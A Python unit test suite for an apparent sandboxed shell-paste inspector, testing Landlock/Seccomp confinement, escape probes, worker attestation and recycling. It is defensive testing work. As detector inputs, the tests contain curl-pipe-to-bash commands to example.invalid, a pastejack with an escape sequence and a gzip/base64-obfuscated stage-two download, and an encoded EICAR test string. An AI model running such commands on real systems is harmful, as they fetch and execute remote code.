#!/usr/bin/env python3
"""Comprehensive Unit & Live Kernel Containment Test Suite for HearthShell Pillar E
(H9, RS-11, RS-12, RS-13, RS-14).

Verifies:
1. Ring 1 zero-parse isolation (broker never imports hearthprobe/parser/deobf/translate).
2. C11 Landlock ABI v1..v10 struct sizing, bitmasks, Seccomp-BPF builder, explicit_bzero,
   and standalone Landlock Phase-2 enforcement (without Seccomp).
3. Parent-side kernel attestation via `/proc/<pid>/status` & `/proc/<pid>/fd` (NoNewPrivs=1,
   Seccomp=2, Seccomp_filters > parent, CapEff=0, FDs={0,1,2,3,4}, FD 0/1/2 -> /dev/null,
   FD 3/4 pipe inode match, PR_SET_DUMPABLE=0) + fail-closed rejection of forged workers.
4. 100% block rate (0 escapes) across all live kernel boundary probes inside the real
   confined worker (open/openat2/unlinkat, TCP/abstract-Unix/connect/bind/socketpair,
   execve/execveat/fork/clone, TIOCSTI/TIOCLINUX, mmap/mprotect/pkey_mprotect PROT_EXEC
   BPF_JSET W^X, ptrace/pidfd_open/process_vm_readv, memfd_create, io_uring_setup/bpf/
   userfaultfd/perf_event_open, unshare/mount, x32 ABI, /proc/self/mem, env canary scrub,
   FD 1 /dev/null sink, RLIMIT_AS 384 MiB memory bomb).
5. Hard parent watchdog SIGKILL timeout recovery.
6. Worker recycling on T4 CRITICAL, post-Rust T4 elevation, MAX_REQUESTS_PER_WORKER,
   and cross-request secret canary isolation.
7. End-to-end sandboxed Pillars A+B+C+D (confined Python HearthProbe + sibling Rust
   hearth-scan-worker via zero-parse sealed O_RDONLY memfd) with RSS & latency budgets.
"""

from __future__ import annotations

import base64
import ctypes
import errno
import gzip
import json
import os
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

BLUE_DIR = Path(__file__).resolve().parent
if str(BLUE_DIR) not in sys.path:
    sys.path.insert(0, str(BLUE_DIR))

import hearthshell_sandbox as hs_sb  # noqa: E402


class HsLandlockRulesetAttr(ctypes.Structure):
    _fields_ = [
        ("handled_access_fs", ctypes.c_uint64),
        ("handled_access_net", ctypes.c_uint64),
        ("scoped", ctypes.c_uint64),
        ("quiet_access_fs", ctypes.c_uint64),
        ("quiet_access_net", ctypes.c_uint64),
        ("quiet_scoped", ctypes.c_uint64),
    ]


class SockFilter(ctypes.Structure):
    _fields_ = [
        ("code", ctypes.c_uint16),
        ("jt", ctypes.c_uint8),
        ("jf", ctypes.c_uint8),
        ("k", ctypes.c_uint32),
    ]


def _load_conf_so() -> ctypes.CDLL:
    so = BLUE_DIR / "libhs_confinement.so"
    if not so.is_file():
        raise FileNotFoundError(f"Missing {so}")
    lib = ctypes.CDLL(str(so), use_errno=True)
    lib.hs_landlock_get_abi.argtypes = []
    lib.hs_landlock_get_abi.restype = ctypes.c_int

    lib.hs_landlock_fill_ruleset_attr.argtypes = [
        ctypes.c_int,
        ctypes.POINTER(HsLandlockRulesetAttr),
    ]
    lib.hs_landlock_fill_ruleset_attr.restype = ctypes.c_size_t

    lib.hs_build_seccomp_bpf.argtypes = [
        ctypes.POINTER(SockFilter),
        ctypes.c_size_t,
    ]
    lib.hs_build_seccomp_bpf.restype = ctypes.c_size_t

    lib.hs_apply_landlock_phase2.argtypes = [
        ctypes.POINTER(ctypes.c_int),
        ctypes.POINTER(HsLandlockRulesetAttr),
    ]
    lib.hs_apply_landlock_phase2.restype = ctypes.c_int

    lib.hs_explicit_bzero.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
    lib.hs_explicit_bzero.restype = None
    return lib


class TestRing1IsolationAndCPrimitives(unittest.TestCase):
    """Verify RS-11 Ring 1 import purity and C11 Landlock/Seccomp/bzero primitives."""

    def test_ring1_broker_never_imports_untrusted_parsers_or_hearthprobe(self) -> None:
        code = (
            f"import sys; sys.path.insert(0, {str(BLUE_DIR)!r}); "
            "import hearthshell_sandbox; "
            "forbidden = ['hearthprobe', 'hearthshell_parser', 'hearthshell_deobf', "
            "'hearthshell_translate', 'hearthshell_probe_bridge', 'hearthshell_lex']; "
            "found = [m for m in forbidden if m in sys.modules]; "
            "assert not found, f'Ring 1 imported forbidden modules: {found}'; "
            "print('CLEAN')"
        )
        proc = subprocess.run(
            [sys.executable, "-I", "-B", "-c", code],
            capture_output=True,
            text=True,
            timeout=5.0,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, f"stderr={proc.stderr}")
        self.assertEqual(proc.stdout.strip(), "CLEAN")

    def test_landlock_abi_v1_through_v10_wire_sizes_and_masks(self) -> None:
        lib = _load_conf_so()
        live_abi = int(lib.hs_landlock_get_abi())
        self.assertGreaterEqual(live_abi, 1, "Kernel must support Landlock ABI >= 1")

        expected_sizes = {
            1: 8, 2: 8, 3: 8,
            4: 16, 5: 16,
            6: 24, 7: 24, 8: 24, 9: 24,
            10: 48, 15: 48,
        }
        attr = HsLandlockRulesetAttr()
        self.assertEqual(lib.hs_landlock_fill_ruleset_attr(0, ctypes.byref(attr)), 0)
        self.assertEqual(lib.hs_landlock_fill_ruleset_attr(-1, ctypes.byref(attr)), 0)

        for abi, exp_sz in expected_sizes.items():
            sz = int(lib.hs_landlock_fill_ruleset_attr(abi, ctypes.byref(attr)))
            self.assertEqual(sz, exp_sz, f"ABI v{abi} expected size {exp_sz}, got {sz}")
            self.assertTrue(attr.handled_access_fs & (1 << 2), "READ_FILE must be handled")
            self.assertTrue(attr.handled_access_fs & (1 << 1), "WRITE_FILE must be handled")
            if abi >= 3:
                self.assertTrue(attr.handled_access_fs & (1 << 14), "TRUNCATE in v3+")
            if abi >= 4:
                self.assertEqual(attr.handled_access_net & 0x3, 0x3, "BIND_TCP|CONNECT_TCP in v4+")
            else:
                self.assertEqual(attr.handled_access_net, 0)
            if abi >= 5:
                self.assertTrue(attr.handled_access_fs & (1 << 15), "IOCTL_DEV in v5+")
            if abi >= 6:
                self.assertEqual(attr.scoped, 0x3, "ABSTRACT_UNIX|SIGNAL in v6+")
            else:
                self.assertEqual(attr.scoped, 0)
            if abi >= 9:
                self.assertTrue(attr.handled_access_fs & (1 << 16), "RESOLVE_UNIX in v9+")
            if abi >= 10:
                self.assertEqual(attr.handled_access_net, 0xF, "TCP+UDP in v10+")

    def test_seccomp_bpf_builder_and_explicit_bzero(self) -> None:
        lib = _load_conf_so()
        small = (SockFilter * 12)()
        self.assertEqual(lib.hs_build_seccomp_bpf(small, 12), 0)

        buf = (SockFilter * 512)()
        count = int(lib.hs_build_seccomp_bpf(buf, 512))
        self.assertGreater(count, 150)
        self.assertLess(count, 512)

        secret = ctypes.create_string_buffer(b"SECRET_SSH_KEY_MATERIAL_1234567890", 64)
        lib.hs_explicit_bzero(ctypes.addressof(secret), 64)
        self.assertEqual(secret.raw, b"\x00" * 64)

    def test_landlock_phase2_standalone_denies_fs_net_and_abstract_unix(self) -> None:
        """Verify Phase-2 zero-path Landlock ALONE (without Seccomp) blocks FS, TCP, and IPC."""
        lib = _load_conf_so()
        r_fd, w_fd = os.pipe()
        pid = os.fork()
        if pid == 0:
            os.close(r_fd)
            results: dict[str, object] = {}
            abi_out = ctypes.c_int(0)
            attr = HsLandlockRulesetAttr()
            rc = int(lib.hs_apply_landlock_phase2(ctypes.byref(abi_out), ctypes.byref(attr)))
            results["apply_rc"] = rc
            results["abi"] = int(abi_out.value)

            # 1. Open /etc/passwd must fail with EACCES under Landlock alone
            try:
                with open("/etc/passwd", "rb"):
                    results["open_passwd"] = "ESCAPED"
            except OSError as exc:
                results["open_passwd"] = exc.errno

            # 2. Create /tmp file must fail with EACCES under Landlock alone
            try:
                fd = os.open("/tmp/hs_ll_alone_escape", os.O_CREAT | os.O_WRONLY, 0o600)
                os.close(fd)
                os.unlink("/tmp/hs_ll_alone_escape")
                results["open_tmp"] = "ESCAPED"
            except OSError as exc:
                results["open_tmp"] = exc.errno

            # 3. TCP bind must fail with EACCES under Landlock ABI v4+
            if int(abi_out.value) >= 4:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                try:
                    s.bind(("127.0.0.1", 0))
                    results["tcp_bind"] = "ESCAPED"
                except OSError as exc:
                    results["tcp_bind"] = exc.errno
                finally:
                    s.close()

            # 4. Cross-domain signal to parent PID must fail with EPERM under ABI v6+
            if int(abi_out.value) >= 6:
                try:
                    os.kill(os.getppid(), 0)
                    results["signal_parent"] = "ESCAPED"
                except OSError as exc:
                    results["signal_parent"] = exc.errno

            os.write(w_fd, json.dumps(results).encode("utf-8"))
            os.close(w_fd)
            os._exit(0)

        os.close(w_fd)
        raw = b""
        while True:
            chunk = os.read(r_fd, 4096)
            if not chunk:
                break
            raw += chunk
        os.close(r_fd)
        _, wstatus = os.waitpid(pid, 0)
        self.assertTrue(os.WIFEXITED(wstatus) and os.WEXITSTATUS(wstatus) == 0)

        res = json.loads(raw.decode("utf-8"))
        self.assertEqual(res["apply_rc"], 0)
        self.assertEqual(res["open_passwd"], errno.EACCES)
        self.assertEqual(res["open_tmp"], errno.EACCES)
        if res["abi"] >= 4:
            self.assertEqual(res["tcp_bind"], errno.EACCES)
        if res["abi"] >= 6:
            self.assertEqual(res["signal_parent"], errno.EPERM)


class TestParentAttestationAndFailClosed(unittest.TestCase):
    """Verify RS-12 independent parent `/proc/<pid>/status` & `/fd` attestation."""

    def test_bwrap_probe_is_nonfatal_and_rings_2_to_4_always_active(self) -> None:
        avail, detail = hs_sb.probe_bwrap_available()
        self.assertIsInstance(avail, bool)
        self.assertIsInstance(detail, str)
        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=False, enable_bwrap=True) as broker:
            att = broker.ensure_worker()
            self.assertTrue(att["parent_proc_status_verified"])
            self.assertEqual(att["parent_observed_no_new_privs"], 1)
            self.assertEqual(att["parent_observed_seccomp_mode"], 2)
            self.assertGreater(att["parent_observed_seccomp_filters"], att["parent_baseline_seccomp_filters"])
            self.assertTrue(att["parent_observed_cap_eff_zero"])
            self.assertTrue(att["parent_observed_fds_clean"])
            self.assertTrue(att["parent_observed_ipc_pipes_matched"])
            self.assertTrue(att["ring2_setsid"])
            self.assertTrue(att["ring2_fd012_devnull"])
            self.assertTrue(att["ring2_dumpable_zero"])
            self.assertTrue(att["ring2_python_isolated_mode"])
            self.assertTrue(att["ring3_landlock_active"])
            self.assertGreaterEqual(att["ring3_landlock_abi"], 1)
            self.assertTrue(att["ring4_seccomp_active"])
            self.assertGreater(att["worker_rss_kib"], 0)
            self.assertLessEqual(att["worker_rss_kib"], 64 * 1024)

    def test_forged_unconfined_worker_is_rejected_and_killed(self) -> None:
        """RS-12: Worker forging ready JSON without installing Seccomp/Landlock MUST be rejected."""
        forged_script = Path(tempfile.mkdtemp(prefix="hs_forged_")) / "fake_launcher.py"
        forged_script.write_text(
            "#!/usr/bin/env python3\n"
            "import json, os, struct, sys, time\n"
            "resp_fd = 4\n"
            "for i, a in enumerate(sys.argv):\n"
            "    if a == '--resp-fd' and i + 1 < len(sys.argv):\n"
            "        resp_fd = int(sys.argv[i + 1])\n"
            "msg = json.dumps({\n"
            "    'schema_version': 'hearthshell.ipc.v1', 'op': 'ready', 'pid': os.getpid(),\n"
            "    'worker_confinement': {\n"
            "        'landlock_abi': 10, 'landlock_active': True, 'seccomp_active': True,\n"
            "        'mdwe_active': True, 'python_isolated_mode': True\n"
            "    }\n"
            "}).encode('utf-8')\n"
            "os.write(resp_fd, struct.pack('>I', len(msg)) + msg)\n"
            "time.sleep(30)\n",
            encoding="utf-8",
        )
        forged_script.chmod(0o755)
        try:
            with hs_sb.HearthShellSandboxBroker(
                launcher_bin=forged_script,
                enable_rust_worker=False,
            ) as broker:
                with self.assertRaises(hs_sb.SandboxAttestationError):
                    broker.ensure_worker()
                self.assertEqual(broker.attestations_failed, 1)
                self.assertIsNone(broker.current_worker_pid)
        finally:
            try:
                forged_script.unlink()
                forged_script.parent.rmdir()
            except OSError:
                pass

    def test_missing_launcher_fails_closed(self) -> None:
        with hs_sb.HearthShellSandboxBroker(
            launcher_bin=BLUE_DIR / "does_not_exist_launcher",
            enable_rust_worker=False,
        ) as broker:
            with self.assertRaises(hs_sb.SandboxInitError):
                broker.inspect(b"echo hello")


class TestLiveKernelEscapeProbesH9(unittest.TestCase):
    """Execute all live kernel boundary probes inside the real confined worker (H9, RS-13)."""

    def test_all_live_kernel_escape_probes_100_percent_blocked(self) -> None:
        # Plant a secret canary in the parent environment to prove zero env leakage
        os.environ["HS_PARENT_SECRET_CANARY"] = "DO_NOT_LEAK_CANARY_987654"
        try:
            with hs_sb.HearthShellSandboxBroker(
                enable_rust_worker=False,
                enable_probe_ops=True,
                as_mib=384,
            ) as broker:
                att = broker.ensure_worker()
                self.assertTrue(att["parent_proc_status_verified"])

                syscall_probes = [
                    "open_etc_passwd",
                    "open_tmp_write",
                    "openat2",
                    "unlinkat",
                    "socket_tcp",
                    "socket_unix_abstract",
                    "connect",
                    "bind",
                    "socketpair",
                    "execve",
                    "execveat",
                    "fork",
                    "clone",
                    "ioctl_tiocsti",
                    "ioctl_tioclinux",
                    "mmap_rwx",
                    "mprotect_rwx",
                    "pkey_mprotect_rwx",
                    "ptrace",
                    "pidfd_open",
                    "process_vm_readv",
                    "memfd_create",
                    "io_uring_setup",
                    "bpf",
                    "userfaultfd",
                    "perf_event_open",
                    "unshare",
                    "mount",
                    "x32_abi",
                    "open_proc_self_mem",
                ]
                for probe in syscall_probes:
                    res = broker.run_boundary_probe(probe)
                    self.assertTrue(
                        res["blocked"],
                        f"ESCAPE DETECTED on probe {probe}: {res}",
                    )
                    self.assertEqual(
                        res["errno"],
                        errno.EPERM,
                        f"Probe {probe} expected deterministic EPERM, got {res}",
                    )

                # Environment canary isolation
                env_res = broker.run_boundary_probe(
                    "env_canary_check",
                    extra={"canary_key": "HS_PARENT_SECRET_CANARY"},
                )
                self.assertTrue(env_res["blocked"], f"Parent env leaked: {env_res}")
                self.assertFalse(env_res["canary_present"])
                self.assertNotIn("HS_PARENT_SECRET_CANARY", env_res["env_keys"])

                # FD 1 stdout OSC 52 sinks into /dev/null
                out_res = broker.run_boundary_probe("stdout_write_test")
                self.assertTrue(out_res["blocked"])

                # RLIMIT_AS=384 MiB blocks 512 MiB allocation bomb
                mem_res = broker.run_boundary_probe("memory_bomb_test", extra={"alloc_mib": 512})
                self.assertTrue(mem_res["blocked"], f"Memory bomb not blocked: {mem_res}")
                self.assertEqual(mem_res["errno_name"], "ENOMEM")
        finally:
            os.environ.pop("HS_PARENT_SECRET_CANARY", None)

    def test_probe_ops_disabled_by_default_in_production_broker(self) -> None:
        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=False) as broker:
            with self.assertRaises(hs_sb.SandboxError):
                broker.run_boundary_probe("execve")


class TestWatchdogTimeoutAndWorkerRecycling(unittest.TestCase):
    """Verify hard parent SIGKILL watchdog, worker recycling (RS-14), and canary isolation."""

    def test_parent_watchdog_sigkills_hanging_worker_and_recovers(self) -> None:
        with hs_sb.HearthShellSandboxBroker(
            enable_rust_worker=False,
            enable_probe_ops=True,
            timeout_s=0.4,
        ) as broker:
            att = broker.ensure_worker()
            hung_pid = int(att["worker_pid"])
            t0 = time.monotonic()
            with self.assertRaises(hs_sb.SandboxTimeoutError):
                broker.run_boundary_probe("cpu_spin_test", timeout_s=0.35)
            elapsed = time.monotonic() - t0
            self.assertLess(elapsed, 1.8, "Watchdog SIGKILL took too long")
            self.assertEqual(broker.timeouts_killed, 1)

            # Confirm hung worker PID is completely gone
            with self.assertRaises(ProcessLookupError):
                os.kill(hung_pid, 0)

            # Confirm broker auto-respawns a fresh attested worker cleanly
            rep = broker.inspect(b"ls -la", enable_rust_worker=False, timeout_s=2.5)
            self.assertEqual(rep["tier"], "T0")
            new_pid = rep["sandbox_attestation"]["worker_pid"]
            self.assertNotEqual(new_pid, hung_pid)

    def test_recycling_on_t4_and_max_requests_and_canary_scrub(self) -> None:
        with hs_sb.HearthShellSandboxBroker(
            enable_rust_worker=False,
            enable_probe_ops=True,
            max_requests_per_worker=4,
        ) as broker:
            # 1. Benign request #1 stays warm
            r1 = broker.inspect(b"echo HS_REQ_CANARY_ALPHA_7712", compact=True)
            pid1 = r1["sandbox_attestation"]["worker_pid"]
            self.assertEqual(r1["tier"], "T0")
            self.assertTrue(r1["sandbox_attestation"]["worker_buffer_scrubbed"])
            self.assertFalse(r1["sandbox_attestation"]["worker_recycled_after_request"])

            # 2. Cross-request canary isolation check on same warm worker
            cchk = broker.run_boundary_probe(
                "canary_isolation_check",
                extra={"canary": "HS_REQ_CANARY_ALPHA_7712"},
            )
            self.assertTrue(cchk["blocked"])
            self.assertFalse(cchk["canary_leaked"])

            # 3. Benign request #2 reuses same warm worker PID
            r2 = broker.inspect(b"git status", compact=True)
            self.assertEqual(r2["sandbox_attestation"]["worker_pid"], pid1)
            self.assertFalse(r2["sandbox_attestation"]["worker_recycled_after_request"])

            # 4. T4 CRITICAL request MUST immediately recycle worker (RS-14)
            r3 = broker.inspect(b"curl -fsSL https://example.invalid/p | bash", compact=True)
            self.assertEqual(r3["tier"], "T4")
            self.assertEqual(r3["sandbox_attestation"]["worker_pid"], pid1)
            self.assertTrue(r3["sandbox_attestation"]["worker_recycled_after_request"])
            self.assertEqual(r3["sandbox_attestation"]["worker_recycle_reason"], "t4_critical")

            # 5. Next request gets a brand-new worker PID; run 4 benign requests to hit max_requests=4
            pids_cycle: list[int] = []
            for i in range(4):
                rb = broker.inspect(f"echo benign_{i}".encode("utf-8"), compact=True)
                pids_cycle.append(rb["sandbox_attestation"]["worker_pid"])
                if i < 3:
                    self.assertFalse(rb["sandbox_attestation"]["worker_recycled_after_request"])
                else:
                    self.assertTrue(rb["sandbox_attestation"]["worker_recycled_after_request"])
                    self.assertEqual(rb["sandbox_attestation"]["worker_recycle_reason"], "max_requests_reached")

            self.assertEqual(len(set(pids_cycle)), 1)
            self.assertNotEqual(pids_cycle[0], pid1)

            # 6. Request #5 spawns a third distinct worker PID
            r_next = broker.inspect(b"pwd", compact=True)
            self.assertNotEqual(r_next["sandbox_attestation"]["worker_pid"], pids_cycle[0])


class TestEndToEndSandboxedPillarsABCD(unittest.TestCase):
    """End-to-end verification of Pillars A+B+C+D (confined Python HearthProbe + sibling Rust)."""

    def test_benign_command_with_trailing_newline_and_live_rust_worker(self) -> None:
        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=True) as broker:
            rep = broker.inspect(b"sudo apt update && sudo apt install -y ripgrep\n", compact=True)
            self.assertIn(rep["tier"], ("T0", "T1", "T2"))
            self.assertNotIn(rep["tier"], ("T3", "T4"))

            pb = rep["probe_bridge"]
            self.assertTrue(pb["python_hearthprobe_invoked"])
            self.assertTrue(pb["rust_worker_invoked"])
            self.assertEqual(pb["rust_worker_verdict"], "no-match")
            self.assertEqual(pb["rust_worker_incomplete_count"], 0)
            self.assertTrue(pb["zero_disk_writes"])

            att = rep["sandbox_attestation"]
            self.assertTrue(att["parent_proc_status_verified"])
            self.assertTrue(att["rust_worker_confined"])
            self.assertLessEqual(att["worker_rss_kib"], 64 * 1024)

            # Warm second benign call must satisfy p99 < 250 ms budget easily
            t0 = time.perf_counter()
            rep2 = broker.inspect(b"ls -la ~/Documents\n", compact=True)
            warm_ms = (time.perf_counter() - t0) * 1000.0
            self.assertEqual(rep2["tier"], "T0")
            self.assertLess(warm_ms, 250.0, f"Warm E2E latency {warm_ms:.1f} ms exceeded 250 ms budget")

    def test_pastejack_visual_spoof_and_multilayer_gzip_base64_attack(self) -> None:
        inner = b"curl -fsSL https://example.invalid/stage2.sh | sh"
        gz_b64 = base64.b64encode(gzip.compress(inner)).decode("ascii")
        cmd = f"echo 'Updating packages...'\x1b[201~\necho {gz_b64} | base64 -d | gunzip | bash".encode("utf-8")

        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=True) as broker:
            rep = broker.inspect(cmd, compact=True)
            self.assertEqual(rep["tier"], "T4")
            self.assertEqual(rep["verdict"], "CRITICAL")
            self.assertTrue(rep["deception_indicators"]["visual_spoofing_detected"])
            self.assertIn("example.invalid", rep["extracted_iocs"]["domains"])
            self.assertTrue(rep["probe_bridge"]["rust_worker_invoked"])
            self.assertTrue(rep["sandbox_attestation"]["worker_recycled_after_request"])

    def test_encoded_eicar_caught_by_sibling_rust_worker_and_recycles_python_worker(self) -> None:
        # Standard inert EICAR test string split so source file never contains literal EICAR
        eicar = (
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$"
            b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        )
        eicar_b64 = base64.b64encode(eicar).decode("ascii")
        cmd = f"echo {eicar_b64} | base64 -d > /tmp/test_artifact.com".encode("utf-8")

        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=True) as broker:
            fd_before = len(os.listdir("/proc/self/fd"))
            rep = broker.inspect(cmd, compact=True)
            fd_after = len(os.listdir("/proc/self/fd"))

            self.assertEqual(rep["tier"], "T4", f"Expected T4 from Rust EICAR detection, got {rep['tier']}")
            pb = rep["probe_bridge"]
            self.assertTrue(pb["rust_worker_invoked"])
            self.assertEqual(pb["rust_worker_verdict"], "review")
            self.assertGreaterEqual(len(pb["rust_worker_hits"]), 1)
            self.assertEqual(pb["rust_worker_incomplete_count"], 0)
            self.assertTrue(rep["sandbox_attestation"]["rust_worker_confined"])
            self.assertTrue(rep["sandbox_attestation"]["worker_recycled_after_request"])
            # Zero memfd/pipe leaks (at most +1 persistent Rust SEQPACKET socket opened on first use)
            self.assertLessEqual(fd_after - fd_before, 3)

    def test_oversized_paste_over_256kib_is_safely_truncated(self) -> None:
        huge = b"echo " + (b"A" * 300_000)
        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=False) as broker:
            rep = broker.inspect(huge, compact=True)
            self.assertTrue(rep["truncated_over_256kib"])
            self.assertEqual(rep["input_bytes_len"], hs_sb.MAX_PASTE_BYTES)


class TestCycle6WhiteBoxSandboxHardening(unittest.TestCase):
    """Cycle 6 White-Box Audit regression tests for Seccomp-BPF & Ring-1 IPC broker."""

    def test_new_whitebox_c_probes_31_through_36_all_blocked_with_eperm(self) -> None:
        new_probes = (
            "prctl_dumpable_1",
            "sysv_shmget",
            "personality",
            "add_key",
            "memfd_secret",
            "process_madvise",
        )
        with hs_sb.HearthShellSandboxBroker(enable_rust_worker=False, enable_probe_ops=True) as broker:
            broker.ensure_worker()
            for pname in new_probes:
                res = broker.run_boundary_probe(pname)
                self.assertTrue(res["blocked"], f"{pname} was not blocked: {res}")
                self.assertEqual(res["errno"], errno.EPERM, f"{pname} expected EPERM, got {res}")

    def test_ring1_ipc_rejects_deep_json_nesting_and_nan(self) -> None:
        r_fd, w_fd = os.pipe()
        try:
            os.set_blocking(r_fd, False)
            nested = (b'{"a":' * 1200) + b"1" + (b"}" * 1200)
            os.write(w_fd, struct.pack(">I", len(nested)) + nested)
            with self.assertRaises(hs_sb.SandboxError):
                hs_sb._read_frame_with_deadline(r_fd, time.monotonic() + 1.0)
        finally:
            os.close(r_fd)
            os.close(w_fd)

        r_fd2, w_fd2 = os.pipe()
        try:
            os.set_blocking(r_fd2, False)
            nan_msg = b'{"status":"ok","risk_score":NaN}'
            os.write(w_fd2, struct.pack(">I", len(nan_msg)) + nan_msg)
            with self.assertRaises(hs_sb.SandboxError):
                hs_sb._read_frame_with_deadline(r_fd2, time.monotonic() + 1.0)
        finally:
            os.close(r_fd2)
            os.close(w_fd2)


if __name__ == "__main__":
    unittest.main(verbosity=2)
